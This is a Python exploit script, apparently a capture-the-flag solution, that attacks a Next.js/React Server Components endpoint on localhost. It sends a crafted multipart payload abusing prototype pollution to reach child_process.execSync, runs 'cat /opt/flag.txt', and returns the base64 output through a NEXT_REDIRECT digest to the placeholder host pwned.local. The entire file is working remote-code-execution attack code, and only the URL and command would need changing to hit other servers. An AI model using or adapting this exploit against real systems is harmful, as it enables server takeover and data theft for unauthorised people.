import requests
import base64
import re
import urllib.parse

def exploit():
    url = "http://localhost:5555/"
    
    cmd = "cat /opt/flag.txt"

    js_code = f"""
    var out = '';
    var isErr = false;
    try {{
        out = process.mainModule.require('child_process').execSync('{cmd}').toString('base64');
    }} catch(e) {{
        out = Buffer.from(e.toString()).toString('base64');
        isErr = true;
    }}
    var err = new Error('NEXT_REDIRECT');
    var param = isErr ? 'err=' : 'out=';
    err.digest = 'NEXT_REDIRECT;replace;http://pwned.local/?' + param + encodeURIComponent(out) + ';303;';
    throw err;
    """
    
    js_code_escaped = js_code.replace("\\", "\\\\").replace('"', '\\"').replace("\n", " ")

    payload_0 = (
        '{"then":"$1:\\u005f\\u005fproto\\u005f\\u005f:then","status":"resolved_model","reason":-1,'
        '"value":"{\\"then\\":\\"$B1337\\"}","_response":{'
        f'"_prefix":"{js_code_escaped}",'
        '"_formData":{"get":"$1:\\u0063onstructor:\\u0063onstructor"}}}'
    )

    body = (
        "------WebKitFormBoundaryx8jO2oVc6SWP3Sad\r\n"
        'Content-Disposition: form-data; name="0"\r\n'
        "\r\n"
        f"{payload_0}\r\n"
        "------WebKitFormBoundaryx8jO2oVc6SWP3Sad\r\n"
        'Content-Disposition: form-data; name="1"\r\n'
        "\r\n"
        '"$@0"\r\n'
        "------WebKitFormBoundaryx8jO2oVc6SWP3Sad--\r\n"
    )

    headers = {
        "Next-Action": "x",
        "Content-Type": "multipart/form-data; boundary=----WebKitFormBoundaryx8jO2oVc6SWP3Sad"
    }

    print(f"[*] Sending React2Shell exploit to {url}...")
    try:
        response = requests.post(url, headers=headers, data=body, timeout=10, allow_redirects=False)
        print(f"[*] Server responded with status: {response.status_code}")
        
        if 'x-action-redirect' in response.headers:
            redirect_url = response.headers['x-action-redirect']
            print(f"[*] Redirect Header: {redirect_url}")
            
            match_out = re.search(r'out=([^&;]+)', redirect_url)
            if match_out:
                out_b64 = urllib.parse.unquote(match_out.group(1))
                out_b64 += "=" * ((4 - len(out_b64) % 4) % 4)
                decoded = base64.b64decode(out_b64).decode('utf-8', errors='ignore')
                print("\n[+] Success! Command Output / Flag:")
                print("-----------------------------------")
                print(decoded.strip())
                print("-----------------------------------")
                
            match_err = re.search(r'err=([^&;]+)', redirect_url)
            if match_err:
                err_b64 = urllib.parse.unquote(match_err.group(1))
                err_b64 += "=" * ((4 - len(err_b64) % 4) % 4)
                decoded = base64.b64decode(err_b64).decode('utf-8', errors='ignore')
                print("\n[-] Execution Error:")
                print(decoded.strip())
        else:
            print("[-] Exploit failed or X-Action-Redirect header not found.")
            print(response.text[:500])
            
    except Exception as e:
        print(f"[-] Request failed: {e}")

if __name__ == "__main__":
    exploit()